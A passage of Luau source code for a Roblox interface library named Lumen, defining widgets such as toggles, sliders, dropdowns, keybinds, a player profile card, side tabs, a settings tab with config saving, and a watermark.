			local active = false
			local function setScroll(v)
				local sc = container:IsA("ScrollingFrame") and container or container:FindFirstAncestorOfClass("ScrollingFrame")
				if sc then
					sc.ScrollingEnabled = v
				end
			end
			local function upd(i)
				local p, s = ref.AbsolutePosition, ref.AbsoluteSize
				onMove(math.clamp((i.Position.X - p.X) / math.max(s.X, 1), 0, 1))
			end
			conn(hitF.InputBegan:Connect(function(i)
				if isPress(i) then
					active = true
					setScroll(false)
					upd(i)
				end
			end))
			conn(UIS.InputChanged:Connect(function(i)
				if active and isMove(i) then
					upd(i)
				end
			end))
			conn(UIS.InputEnded:Connect(function(i)
				if active and isPress(i) then
					active = false
					setScroll(true)
				end
			end))
		end

		function host:CreateSection(title)
			local f = New("Frame", {
				Size = UDim2.new(1, 0, 0, 20),
				BackgroundTransparency = 1,
				Parent = container,
			})
			local bar = New("Frame", {
				Position = UDim2.fromOffset(2, 4),
				Size = UDim2.fromOffset(3, 12),
				BorderSizePixel = 0,
				Parent = f,
			}, { Corner(2) })
			acc(bar, "BackgroundColor3")
			Label(f, string.upper(title or "Section"), 10, Enum.Font.GothamBold, T.Sub, UDim2.fromOffset(12, 0), UDim2.new(1, -14, 1, 0))
			return base(f, {})
		end

		function host:CreateLabel(t)
			local f = card(26)
			local l = Label(f, tostring(t), 10, Enum.Font.Gotham, T.Sub)
			return base(f, {
				Set = function(_, v)
					l.Text = tostring(v)
				end,
			})
		end

		function host:CreateParagraph(c)
			c = c or {}
			local f = card(0)
			f.AutomaticSize = Enum.AutomaticSize.Y
			f.Size = UDim2.new(1, 0, 0, 0)
			Pad(10, 8, 10, 8).Parent = f
			List(3).Parent = f
			local t = New("TextLabel", {
				BackgroundTransparency = 1,
				Size = UDim2.new(1, 0, 0, 14),
				Font = Enum.Font.GothamBold,
				TextSize = 11,
				TextColor3 = T.Text,
				TextXAlignment = Enum.TextXAlignment.Left,
				Text = c.Title or "",
				Parent = f,
			})
			local b = New("TextLabel", {
				BackgroundTransparency = 1,
				Size = UDim2.new(1, 0, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				Font = Enum.Font.Gotham,
				TextSize = 10,
				TextColor3 = T.Sub,
				TextWrapped = true,
				TextXAlignment = Enum.TextXAlignment.Left,
				TextYAlignment = Enum.TextYAlignment.Top,
				Text = c.Content or "",
				Parent = f,
			})
			return base(f, {
				Set = function(_, n)
					t.Text = n.Title or t.Text
					b.Text = n.Content or b.Text
				end,
			})
		end

		function host:CreateDivider()
			local d = New("Frame", {
				Size = UDim2.new(1, 0, 0, 1),
				BackgroundColor3 = T.Line,
				BackgroundTransparency = 0.85,
				BorderSizePixel = 0,
				Parent = container,
			})
			return base(d, {})
		end

		function host:CreateImage(c)
			c = c or {}
			local h = c.Height or 90
			local f = card(h + 12)
			local img = New("ImageLabel", {
				Position = UDim2.fromOffset(6, 6),
				Size = UDim2.new(1, -12, 0, h),
				BackgroundTransparency = 1,
				ScaleType = Enum.ScaleType[c.ScaleType or "Fit"] or Enum.ScaleType.Fit,
				Parent = f,
			}, { Corner(6) })
			if c.Image then
				applyImage(img, c.Image)
			end
			return base(f, {
				Set = function(_, src)
					applyImage(img, src)
				end,
			})
		end

		local function profileImpl(c)
			c = c or {}
			local pl = Players.LocalPlayer
			local f = card(76)
			-- avatar (circle + accent ring + online dot)
			local av = New("ImageLabel", {
				Position = UDim2.fromOffset(10, 10),
				Size = UDim2.fromOffset(56, 56),
				BackgroundColor3 = T.Panel,
				BorderSizePixel = 0,
				ScaleType = Enum.ScaleType.Crop,
				Image = string.format("rbxthumb://type=AvatarHeadShot&id=%d&w=150&h=150", pl.UserId),
				Parent = f,
			}, { Corner(28) })
			local avs = New("UIStroke", { Thickness = 2, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = av })
			acc(avs, "Color")
			New("Frame", {
				AnchorPoint = Vector2.new(1, 1),
				Position = UDim2.new(1, 1, 1, 1),
				Size = UDim2.fromOffset(14, 14),
				BackgroundColor3 = T.Green,
				BorderSizePixel = 0,
				ZIndex = 3,
				Parent = av,
			}, { Corner(7), New("UIStroke", { Color = T.Card, Thickness = 2 }) })
			-- if the thumbnail never loads, try the API, then show the first letter
			task.spawn(function()
				task.wait(2)
				if av.Parent and not av.IsLoaded then
					local ok, url = pcall(function()
						return Players:GetUserThumbnailAsync(pl.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size150x150)
					end)
					if ok and url and url ~= "" then
						av.Image = url
					end
				end
				task.wait(2)
				if av.Parent and not av.IsLoaded then
					av.Image = ""
					New("TextLabel", {
						BackgroundTransparency = 1,
						Size = UDim2.fromScale(1, 1),
						Font = Enum.Font.GothamBold,
						TextSize = 24,
						TextColor3 = T.Text,
						Text = string.upper(string.sub(pl.Name, 1, 1)),
						Parent = av,
					})
				end
			end)
			local dn = c.Title or (pl.DisplayName ~= "" and pl.DisplayName or pl.Name)
			local n1 = Label(f, dn, 13, Enum.Font.GothamBold, T.Text, UDim2.fromOffset(76, 10), UDim2.new(1, -84, 0, 18))
			n1.TextTruncate = Enum.TextTruncate.AtEnd
			local n2 = Label(f, c.Subtitle or ("@" .. pl.Name), 10, Enum.Font.Gotham, T.Sub, UDim2.fromOffset(76, 28), UDim2.new(1, -84, 0, 14))
			n2.TextTruncate = Enum.TextTruncate.AtEnd
			-- little stat chips
			local chips = New("Frame", {
				Position = UDim2.fromOffset(76, 46),
				Size = UDim2.new(1, -84, 0, 18),
				BackgroundTransparency = 1,
				Parent = f,
			}, { List(4, true) })
			chips.UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
			local function chip(text, col)
				New("TextLabel", {
					Size = UDim2.fromOffset(0, 18),
					AutomaticSize = Enum.AutomaticSize.X,
					BackgroundColor3 = col or T.Panel,
					BackgroundTransparency = 0.35,
					BorderSizePixel = 0,
					Font = Enum.Font.GothamMedium,
					TextSize = 9,
					TextColor3 = T.Text,
					Text = text,
					Parent = chips,
				}, { Corner(9), Pad(7, 0, 7, 0) })
			end
			chip(tostring(pl.AccountAge) .. " days")
			if pl.MembershipType == Enum.MembershipType.Premium then
				chip("Premium", T.Gold)
			end
			chip("ID " .. tostring(pl.UserId))
			return base(f, {})
		end

		function host:CreateProfile(c)
			local ok, res = pcall(profileImpl, c)
			if ok then
				return res
			end
			warn("[LumenMini] CreateProfile failed: " .. tostring(res))
			return host:CreateLabel("Player: " .. tostring(Players.LocalPlayer and Players.LocalPlayer.Name))
		end

		function host:CreateButton(c)
			c = c or {}
			local f = card(c.Description and 42 or 30)
			if c.Description then
				Label(f, c.Name or "Button", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 5), UDim2.new(1, -34, 0, 16))
				Label(f, c.Description, 10, Enum.Font.Gotham, T.Sub, UDim2.fromOffset(10, 22), UDim2.new(1, -34, 0, 14)).TextTruncate = Enum.TextTruncate.AtEnd
			else
				Label(f, c.Name or "Button", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 0), UDim2.new(1, -34, 1, 0))
			end
			Label(f, ">", 14, Enum.Font.GothamMedium, T.Sub, UDim2.new(1, -22, 0, 0), UDim2.fromOffset(14, c.Description and 42 or 30), Enum.TextXAlignment.Center)
			local b = hitbox(f)
			local function fire()
				Tween(f, { BackgroundColor3 = T.Accent }, 0.08).Completed:Connect(function()
					Tween(f, { BackgroundColor3 = T.Card }, 0.25)
				end)
				safe(c.Callback)
			end
			b.MouseButton1Click:Connect(fire)
			return base(f, { Fire = fire })
		end

		function host:CreateToggle(c)
			c = c or {}
			local h = c.Description and 42 or 30
			local f = card(h)
			if c.Description then
				Label(f, c.Name or "Toggle", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 5), UDim2.new(1, -56, 0, 16))
				Label(f, c.Description, 10, Enum.Font.Gotham, T.Sub, UDim2.fromOffset(10, 22), UDim2.new(1, -56, 0, 14)).TextTruncate = Enum.TextTruncate.AtEnd
			else
				Label(f, c.Name or "Toggle", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 0), UDim2.new(1, -56, 1, 0))
			end
			local track = New("Frame", {
				AnchorPoint = Vector2.new(1, 0.5),
				Position = UDim2.new(1, -10, 0.5, 0),
				Size = UDim2.fromOffset(34, 18),
				BorderSizePixel = 0,
				Parent = f,
			}, { Corner(9) })
			local knob = New("Frame", {
				AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, 3, 0.5, 0),
				Size = UDim2.fromOffset(12, 12),
				BackgroundColor3 = Color3.new(1, 1, 1),
				BorderSizePixel = 0,
				Parent = track,
			}, { Corner(6) })
			local b = hitbox(f)
			local o = { CurrentValue = c.CurrentValue == true }
			local function render(instant)
				local tc = o.CurrentValue and T.Accent or T.Off
				local kp = o.CurrentValue and UDim2.new(1, -15, 0.5, 0) or UDim2.new(0, 3, 0.5, 0)
				if instant then
					track.BackgroundColor3 = tc
					knob.Position = kp
					return
				end
				Tween(track, { BackgroundColor3 = tc }, 0.18)
				Tween(knob, { Position = kp }, 0.18)
			end
			renders[#renders + 1] = function()
				render(true)
			end
			function o:Set(v, silent)
				o.CurrentValue = v and true or false
				if c.Flag then
					Mini.Flags[c.Flag] = o.CurrentValue
				end
				render()
				if not silent then
					safe(c.Callback, o.CurrentValue)
				end
			end
			function o:Get()
				return o.CurrentValue
			end
			b.MouseButton1Click:Connect(function()
				o:Set(not o.CurrentValue)
			end)
			reg(c.Flag, o, o.CurrentValue)
			render(true)
			if o.CurrentValue then
				safe(c.Callback, true)
			end
			return base(f, o)
		end

		function host:CreateSlider(c)
			c = c or {}
			local min = c.Range and c.Range[1] or 0
			local max = c.Range and c.Range[2] or 100
			local inc = c.Increment or 1
			local f = card(44)
			Label(f, c.Name or "Slider", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 3), UDim2.new(0.6, 0, 0, 18))
			local val = Label(f, "", 10, Enum.Font.GothamMedium, T.Sub, UDim2.new(0.4, -10, 0, 3), UDim2.new(0.6, 0, 0, 18), Enum.TextXAlignment.Right)
			local track = New("Frame", {
				Position = UDim2.new(0, 10, 1, -15),
				Size = UDim2.new(1, -20, 0, 6),
				BackgroundColor3 = T.Off,
				BorderSizePixel = 0,
				Parent = f,
			}, { Corner(3) })
			local fill = New("Frame", {
				Size = UDim2.fromScale(0, 1),
				BorderSizePixel = 0,
				Parent = track,
			}, { Corner(3) })
			acc(fill, "BackgroundColor3")
			New("Frame", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(1, 0.5),
				Size = UDim2.fromOffset(12, 12),
				BackgroundColor3 = Color3.new(1, 1, 1),
				BorderSizePixel = 0,
				Parent = fill,
			}, { Corner(6) })
			local o = { CurrentValue = c.CurrentValue or min }
			function o:Set(v, silent)
				v = math.clamp(round(v, inc), min, max)
				o.CurrentValue = v
				Tween(fill, { Size = UDim2.fromScale(max > min and (v - min) / (max - min) or 0, 1) }, 0.06)
				val.Text = tostring(v) .. (c.Suffix and (" " .. c.Suffix) or "")
				if c.Flag then
					Mini.Flags[c.Flag] = v
				end
				if not silent then
					safe(c.Callback, v)
				end
			end
			function o:Get()
				return o.CurrentValue
			end
			-- double-click the value to type an exact number
			local edit = New("TextBox", {
				Position = UDim2.new(0.4, -10, 0, 3),
				Size = UDim2.new(0.6, 0, 0, 18),
				BackgroundColor3 = T.Panel,
				BackgroundTransparency = 0,
				BorderSizePixel = 0,
				Font = Enum.Font.GothamMedium,
				TextSize = 10,
				TextColor3 = T.Text,
				ClearTextOnFocus = false,
				TextXAlignment = Enum.TextXAlignment.Right,
				Text = "",
				Visible = false,
				ZIndex = 10,
				Parent = f,
			}, { Corner(5), Pad(5, 0, 5, 0) })
			edit.FocusLost:Connect(function()
				if not edit.Visible then
					return
				end
				local n = tonumber(edit.Text)
				if n then
					o:Set(n)
				end
				edit.Visible = false
			end)
			local valBtn = New("TextButton", {
				BackgroundTransparency = 1,
				Text = "",
				AutoButtonColor = false,
				Position = UDim2.new(0.4, -10, 0, 3),
				Size = UDim2.new(0.6, 0, 0, 18),
				ZIndex = 10,
				Parent = f,
			})
			local lastTap = 0
			valBtn.MouseButton1Click:Connect(function()
				local now = os.clock()
				if now - lastTap < 0.35 then
					lastTap = 0
					edit.Text = tostring(o.CurrentValue)
					edit.Visible = true
					edit:CaptureFocus()
				else
					lastTap = now
				end
			end)
			local area = New("TextButton", {
				BackgroundTransparency = 1,
				Text = "",
				AutoButtonColor = false,
				Position = UDim2.new(0, 0, 1, -28),
				Size = UDim2.new(1, 0, 0, 28),
				Parent = f,
			})
			dragArea(area, track, function(x)
				local nv = math.clamp(round(min + (max - min) * x, inc), min, max)
				if nv ~= o.CurrentValue then
					o:Set(nv)
				end
			end)
			reg(c.Flag, o, o.CurrentValue)
			o:Set(o.CurrentValue, true)
			return base(f, o)
		end

		function host:CreateDropdown(c)
			c = c or {}
			local multi = c.MultipleOptions == true
			local f = card(30)
			Label(f, c.Name or "Dropdown", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 0), UDim2.new(0.5, -10, 0, 30))
			local cur = Label(f, "", 10, Enum.Font.Gotham, T.Sub, UDim2.new(0.5, -26, 0, 0), UDim2.new(0.5, 0, 0, 30), Enum.TextXAlignment.Right)
			cur.TextTruncate = Enum.TextTruncate.AtEnd
			local arrow = Label(f, "v", 11, Enum.Font.GothamMedium, T.Sub, UDim2.new(1, -20, 0, 0), UDim2.fromOffset(14, 30), Enum.TextXAlignment.Center)
			local list = New("ScrollingFrame", {
				Position = UDim2.fromOffset(4, 32),
				Size = UDim2.new(1, -8, 0, 0),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ScrollBarThickness = 2,
				CanvasSize = UDim2.new(),
				AutomaticCanvasSize = Enum.AutomaticSize.Y,
				Parent = f,
			}, { List(2) })
			local head = hitbox(f, 30)

			local o = { Open = false, Options = c.Options or {} }
			local sel, buttons = {}, {}
			if type(c.CurrentOption) == "table" then
				for _, v in ipairs(c.CurrentOption) do
					sel[v] = true
				end
			elseif c.CurrentOption ~= nil then
				sel[c.CurrentOption] = true
			end

			local function value()
				if multi then
					local t = {}
					for _, op in ipairs(o.Options) do
						if sel[op] then
							t[#t + 1] = op
						end
					end
					return t
				end
				for _, op in ipairs(o.Options) do
					if sel[op] then
						return op
					end
				end
				return nil
			end

			local function style()
				local v = value()
				if multi then
					cur.Text = #v == 0 and "None" or table.concat(v, ", ")
				else
					cur.Text = v ~= nil and tostring(v) or "None"
				end
				for op, b in pairs(buttons) do
					b.TextColor3 = sel[op] and T.Accent or T.Text
				end
			end
			renders[#renders + 1] = style

			local function layout()
				local lh = math.min(#o.Options * 28, 112)
				Tween(f, { Size = UDim2.new(1, 0, 0, o.Open and (30 + lh + 8) or 30) }, 0.2)
				Tween(list, { Size = UDim2.new(1, -8, 0, o.Open and lh or 0) }, 0.2)
				Tween(arrow, { Rotation = o.Open and 180 or 0 }, 0.2)
			end

			local function commit(silent)
				style()
				local v = value()
				if c.Flag then
					Mini.Flags[c.Flag] = v
				end
				if not silent then
					safe(c.Callback, v)
				end
			end

			local function build()
				for _, b in pairs(buttons) do
					b:Destroy()
				end
				buttons = {}
				for i, op in ipairs(o.Options) do
					local b = New("TextButton", {
						LayoutOrder = i,
						Size = UDim2.new(1, 0, 0, 26),
						BackgroundTransparency = 1,
						BackgroundColor3 = Color3.new(1, 1, 1),
						Text = tostring(op),
						Font = Enum.Font.GothamMedium,
						TextSize = 10,
						TextColor3 = T.Text,
						AutoButtonColor = false,
						Parent = list,
					}, { Corner(6) })
					b.MouseEnter:Connect(function()
						Tween(b, { BackgroundTransparency = 0.9 }, 0.1)
					end)
					b.MouseLeave:Connect(function()
						Tween(b, { BackgroundTransparency = 1 }, 0.1)
					end)
					b.MouseButton1Click:Connect(function()
						if multi then
							sel[op] = (not sel[op]) or nil
						else
							sel = { [op] = true }
							o:Close()
						end
						commit()
					end)
					buttons[op] = b
				end
				commit(true)
			end

			function o:Set(v, silent)
				sel = {}
				if type(v) == "table" then
					for _, x in ipairs(v) do
						sel[x] = true
					end
				elseif v ~= nil then
					sel[v] = true
				end
				commit(silent)
			end
			function o:Refresh(opts)
				o.Options = opts
				sel = {}
				build()
				layout()
			end
			function o:Get()
				return value()
			end
			function o:Close()
				if o.Open then
					o.Open = false
					layout()
					if openDropdown == o then
						openDropdown = nil
					end
				end
			end

			head.MouseButton1Click:Connect(function()
				if o.Open then
					o:Close()
				else
					closeOpenDropdown()
					o.Open = true
					openDropdown = o
					layout()
				end
			end)

			build()
			reg(c.Flag, o, value())
			return base(f, o)
		end

		function host:CreateInput(c)
			c = c or {}
			local f = card(32)
			Label(f, c.Name or "Input", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 0), UDim2.new(0.4, 0, 1, 0))
			local box = New("TextBox", {
				AnchorPoint = Vector2.new(1, 0.5),
				Position = UDim2.new(1, -6, 0.5, 0),
				Size = UDim2.new(0.55, 0, 0, 24),
				BackgroundColor3 = T.Panel,
				BackgroundTransparency = 0.2,
				BorderSizePixel = 0,
				Font = Enum.Font.Gotham,
				TextSize = 10,
				TextColor3 = T.Text,
				PlaceholderColor3 = T.Sub,
				PlaceholderText = c.PlaceholderText or "Type here...",
				ClearTextOnFocus = false,
				Text = tostring(c.CurrentValue or ""),
				Parent = f,
			}, { Corner(6), Pad(6, 0, 6, 0) })
			local o = { CurrentValue = tostring(c.CurrentValue or "") }
			box.FocusLost:Connect(function()
				local v = box.Text
				if c.Numeric then
					local n = tonumber(v)
					if n == nil then
						box.Text = o.CurrentValue
						return
					end
					v = tostring(n)
				end
				o.CurrentValue = v
				box.Text = v
				if c.Flag then
					Mini.Flags[c.Flag] = v
				end
				safe(c.Callback, v)
				if c.RemoveTextAfterFocusLost then
					box.Text = ""
				end
			end)
			function o:Set(t, silent)
				t = tostring(t)
				o.CurrentValue = t
				box.Text = t
				if c.Flag then
					Mini.Flags[c.Flag] = t
				end
				if not silent then
					safe(c.Callback, t)
				end
			end
			function o:Get()
				return o.CurrentValue
			end
			reg(c.Flag, o, o.CurrentValue)
			return base(f, o)
		end

		function host:CreateKeybind(c)
			c = c or {}
			local f = card(30)
			Label(f, c.Name or "Keybind", 11, Enum.Font.GothamMedium, T.Text, UDim2.fromOffset(10, 0), UDim2.new(1, -90, 1, 0))
			local b = New("TextLabel", {
				AnchorPoint = Vector2.new(1, 0.5),
				Position = UDim2.new(1, -6, 0.5, 0),
				Size = UDim2.fromOffset(64, 22),
				BackgroundColor3 = T.Panel,
				BackgroundTransparency = 0.2,
				BorderSizePixel = 0,
				Font = Enum.Font.GothamMedium,
				TextSize = 10,
				TextColor3 = T.Sub,
				Text = "None",
				Parent = f,
			}, { Corner(6) })
			local h = hitbox(f)
			local o = { CurrentKeybind = nil }
			local listening = false
			local function toKey(v)
				if typeof(v) == "EnumItem" then
					return v
				end
				if type(v) == "string" then
					local okk, kc = pcall(function()
						return Enum.KeyCode[v]
					end)
					return okk and kc or nil
				end
				return nil
			end
			function o:Set(v, silent)
				local k = toKey(v)
				o.CurrentKeybind = k
				b.Text = k and k.Name or "None"
				if c.Flag then
					Mini.Flags[c.Flag] = k and k.Name or nil
				end
				if not silent then
					safe(c.OnChange, k)
				end
			end
			function o:Get()
				return o.CurrentKeybind
			end
			h.MouseButton1Click:Connect(function()
				listening = true
				keybindListening = true
				b.Text = "..."
			end)
			conn(UIS.InputBegan:Connect(function(i, gpe)
				if i.UserInputType ~= Enum.UserInputType.Keyboard then
					return
				end
				if listening then
					listening = false
					task.defer(function()
						keybindListening = false
					end)
					if i.KeyCode == Enum.KeyCode.Escape then
						o:Set(nil)
					else
						o:Set(i.KeyCode)
					end
					return
				end
				if not gpe and o.CurrentKeybind and i.KeyCode == o.CurrentKeybind then
					safe(c.Callback, o.CurrentKeybind)
				end
			end))
			o:Set(c.CurrentKeybind, true)
			reg(c.Flag, o, o.CurrentKeybind and o.CurrentKeybind.Name or nil)
			return base(f, o)
		end
	end

	------------------------------------------------------------------
	-- side tabs (polished icon style)
	------------------------------------------------------------------
	function W:SelectTab(tab)
		if W.ActiveTab == tab then
			return
		end
		closeOpenDropdown()
		local old = W.ActiveTab
		if old then
			sfx("tab")
			old.Page.Visible = false
			Tween(old.Button, { BackgroundTransparency = 1 }, 0.15)
			Tween(old.Label, { TextColor3 = T.Sub }, 0.15)
			if old.Icon then
				Tween(old.Icon, { ImageTransparency = 0.35 }, 0.15)
			end
			if old.Chip then
				Tween(old.Chip, { BackgroundTransparency = 0.35 }, 0.15)
			end
			if old.Dot then
				Tween(old.Dot, { BackgroundTransparency = 1 }, 0.15)
			end
		end
		W.ActiveTab = tab
		if old then
			local oi, ni = 0, 0
			for i, t in ipairs(W.Tabs) do
				if t == old then oi = i end
				if t == tab then ni = i end
			end
			tab.Page.Position = UDim2.fromOffset(0, ni >= oi and 10 or -10)
			Tween(tab.Page, { Position = UDim2.new() }, 0.2, Enum.EasingStyle.Quint)
		end
		tab.Page.Visible = true
		Tween(tab.Button, { BackgroundTransparency = 0.72 }, 0.15)
		Tween(tab.Label, { TextColor3 = T.Text }, 0.15)
		if tab.Icon then
			Tween(tab.Icon, { ImageTransparency = 0 }, 0.15)
		end
		if tab.Chip then
			Tween(tab.Chip, { BackgroundTransparency = 0.1 }, 0.15)
		end
		if tab.Dot then
			Tween(tab.Dot, { BackgroundTransparency = 0 }, 0.15)
		end
	end

	function W:CreateTab(name, icon)
		local hasImg = icon ~= nil and icon ~= false and icon ~= ""
		local btn = New("TextButton", {
			Size = UDim2.new(1, 0, 0, hasImg and 56 or 32),
			BackgroundColor3 = T.Accent,
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			AutoButtonColor = false,
			Text = "",
			LayoutOrder = #W.Tabs + 1,
			Parent = TabStrip,
		}, { Corner(8) })
		acc(btn, "BackgroundColor3")
		local lbl = New("TextLabel", {
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(3, 0),
			Size = UDim2.new(1, -6, 1, 0),
			Font = Enum.Font.GothamMedium,
			TextSize = 10,
			TextColor3 = T.Sub,
			Text = tostring(name),
			TextWrapped = true,
			Parent = btn,
		})

		local iconImg, chip
		if hasImg then
			-- rounded chip behind the icon
			chip = New("Frame", {
				AnchorPoint = Vector2.new(0.5, 0),
				Position = UDim2.new(0.5, 0, 0, 6),
				Size = UDim2.fromOffset(34, 34),
				BackgroundColor3 = T.Card,
				BackgroundTransparency = 0.35,
				BorderSizePixel = 0,
				Parent = btn,
			}, { Corner(9) })
			iconImg = New("ImageLabel", {
				Position = UDim2.fromOffset(3, 3),
				Size = UDim2.fromOffset(28, 28),
				BackgroundTransparency = 1,
				ImageTransparency = 0.35,
				ScaleType = Enum.ScaleType.Crop,
				Parent = chip,
			}, { Corner(7) })
			-- numeric icons render through rbxthumb (same as the banner)
			if isIconName(icon) then
				iconImg.Position = UDim2.fromOffset(7, 7)
				iconImg.Size = UDim2.fromOffset(20, 20)
				iconImg.ScaleType = Enum.ScaleType.Fit
				namedIcon(iconImg, icon)
			elseif type(icon) == "number" or tonumber(tostring(icon)) then
				applyImage(iconImg, tonumber(tostring(icon)), 150)
			else
				applyImage(iconImg, tostring(icon))
			end
			lbl.Position = UDim2.fromOffset(3, 41)
			lbl.Size = UDim2.new(1, -6, 1, -45)
			lbl.TextYAlignment = Enum.TextYAlignment.Bottom
			lbl.TextSize = 9
		end

		-- accent underline for the active tab
		local dot = New("Frame", {
			AnchorPoint = Vector2.new(0, 0.5),
			Position = UDim2.new(0, 1, 0.5, 0),
			Size = UDim2.fromOffset(3, 24),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			Parent = btn,
		}, { Corner(2) })
		acc(dot, "BackgroundColor3")

		local page = New("ScrollingFrame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ScrollBarThickness = 2,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			Visible = false,
			Parent = Pages,
		}, { List(5), Pad(0, 2, 4, 6) })
		acc(page, "ScrollBarImageColor3")

		local tab = { Name = tostring(name), Button = btn, Page = page, Icon = iconImg, Chip = chip, Dot = dot, Label = lbl }
		attach(tab, page)
		btn.MouseEnter:Connect(function()
			if W.ActiveTab ~= tab then
				Tween(btn, { BackgroundTransparency = 0.94 }, 0.12)
			end
		end)
		btn.MouseLeave:Connect(function()
			if W.ActiveTab ~= tab then
				Tween(btn, { BackgroundTransparency = 1 }, 0.12)
			end
		end)
		btn.MouseButton1Click:Connect(function()
			W:SelectTab(tab)
		end)
		W.Tabs[#W.Tabs + 1] = tab
		if W.ActiveTab == nil then
			W:SelectTab(tab)
		end
		return tab
	end

	function W:CreateConfigTab(name)
		local tab = W:CreateTab(name or "Settings")
		tab:CreateSection("Look")
		local ACCENTS = {
			Blue = rgb(76, 130, 230),
			Purple = rgb(150, 100, 235),
			Pink = rgb(230, 100, 170),
			Cyan = rgb(60, 190, 220),
			Green = T.Green,
			Gold = T.Gold,
			Red = T.Red,
		}
		tab:CreateDropdown({
			Name = "Accent color",
			Options = { "Blue", "Purple", "Pink", "Cyan", "Green", "Gold", "Red" },
			CurrentOption = "Blue",
			Callback = function(v)
				if v and ACCENTS[v] then
					W:SetRainbow(false)
					local rb = Mini.Options.Lumen_Rainbow
					if rb and rb.Set then
						rb:Set(false, true)
					end
					W:SetAccent(ACCENTS[v])
				end
			end,
		})
		tab:CreateToggle({
			Name = "Rainbow accent",
			Description = "Cycles the accent color automatically",
			Flag = "Lumen_Rainbow",
			Callback = function(v)
				W:SetRainbow(v)
			end,
		})
		tab:CreateToggle({
			Name = "RGB border",
			Description = "Rainbow light looping around the UI",
			Flag = "Lumen_RGBBorder",
			CurrentValue = cfg.RGBBorder ~= false,
			Callback = function(v)
				W:SetRGBBorder(v)
			end,
		})
		tab:CreateSlider({
			Name = "UI size",
			Range = { 60, 140 },
			Increment = 5,
			Suffix = "%",
			CurrentValue = 90,
			Callback = function(v)
				userScale = v / 100
				if not hidden then
					Tween(Scale, { Scale = fit() }, 0.15)
				end
			end,
		})
		tab:CreateKeybind({
			Name = "UI toggle key",
			Flag = "Lumen_ToggleKey",
			CurrentKeybind = toggleKey,
			OnChange = function(k)
				if k then
					W:SetToggleKey(k)
				end
			end,
		})
		tab:CreateSection("Config")
		local cname = "default"
		tab:CreateInput({
			Name = "Name",
			CurrentValue = "default",
			Callback = function(v)
				cname = v
			end,
		})
		tab:CreateButton({
			Name = "Save config",
			Callback = function()
				local ok = Mini:SaveConfig(cname)
				W:Notify({ Title = ok and "Saved" or "Failed", Content = cname, Type = ok and "Success" or "Error" })
			end,
		})
		tab:CreateButton({
			Name = "Load config",
			Callback = function()
				local ok = Mini:LoadConfig(cname)
				W:Notify({ Title = ok and "Loaded" or "Not found", Content = cname, Type = ok and "Success" or "Error" })
			end,
		})
		tab:CreateButton({
			Name = "Destroy UI",
			Callback = function()
				W:Destroy()
			end,
		})
		return tab
	end

	------------------------------------------------------------------
	-- window control
	------------------------------------------------------------------
	function W:Show()
		if not hidden then return end
		hidden = false
		Main.Visible = true
		Scale.Scale = fit() * 0.92
		Tween(Scale, { Scale = fit() }, 0.25, Enum.EasingStyle.Back)
	end

	function W:Hide()
		if hidden then return end
		hidden = true
		Tween(Scale, { Scale = fit() * 0.92 }, 0.15)
		task.delay(0.15, function()
			if hidden then
				Main.Visible = false
			end
		end)
	end

	function W:Toggle()
		if hidden then W:Show() else W:Hide() end
	end

	------------------------------------------------------------------
	-- rainbow accent / toggle key / watermark
	------------------------------------------------------------------
	local rainbow = false
	local rainbowConn = nil
	cleanups[#cleanups + 1] = function()
		if rainbowConn then
			rainbowConn:Disconnect()
			rainbowConn = nil
		end
	end

	function W:SetRainbow(v)
		v = v == true
		if rainbow == v then
			return
		end
		rainbow = v
		if v then
			local t0 = os.clock()
			rainbowConn = RunService.RenderStepped:Connect(function()
				local hue = ((os.clock() - t0) * 0.25) % 1
				W:SetAccent(Color3.fromHSV(hue, 0.65, 1))
			end)
		elseif rainbowConn then
			rainbowConn:Disconnect()
			rainbowConn = nil
		end
	end

	function W:IsRainbow()
		return rainbow
	end

	function W:SetToggleKey(key)
		if typeof(key) == "EnumItem" then
			toggleKey = key
			return true
		end
		return false
	end

	function W:GetToggleKey()
		return toggleKey
	end

	function W:CreateWatermark()
		if W.Watermark then
			W.Watermark.Destroy()
		end
		local pill = New("Frame", {
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -12, 0, 12),
			Size = UDim2.fromOffset(10, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = T.Bg,
			BackgroundTransparency = 0.12,
			BorderSizePixel = 0,
			ZIndex = 250,
			Parent = Gui,
		}, { Corner(11), Pad(10, 2, 10, 2) })
		local wst = New("UIStroke", {
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			Thickness = 1.2,
			Transparency = 0.55,
			Parent = pill,
		})
		acc(wst, "Color")
		local wtxt = New("TextLabel", {
			BackgroundTransparency = 1,
			Size = UDim2.fromOffset(0, 16),
			AutomaticSize = Enum.AutomaticSize.X,
			Font = Enum.Font.GothamMedium,
			TextSize = 10,
			TextColor3 = T.Sub,
			Text = "Lumen v" .. Mini.Version,
			TextXAlignment = Enum.TextXAlignment.Center,
			Parent = pill,
		})
		local placeName = "..."
		task.spawn(function()
			pcall(function()
				local info = MarketplaceService:GetProductInfo(game.PlaceId)
				if info and info.Name then
					placeName = info.Name
				end
			end)
		end)
		local frames, fps = 0, 0
		local fpsConn = RunService.RenderStepped:Connect(function()
			frames = frames + 1
		end)
		local alive = true
		task.spawn(function()
			while alive and pill.Parent do
				task.wait(1)
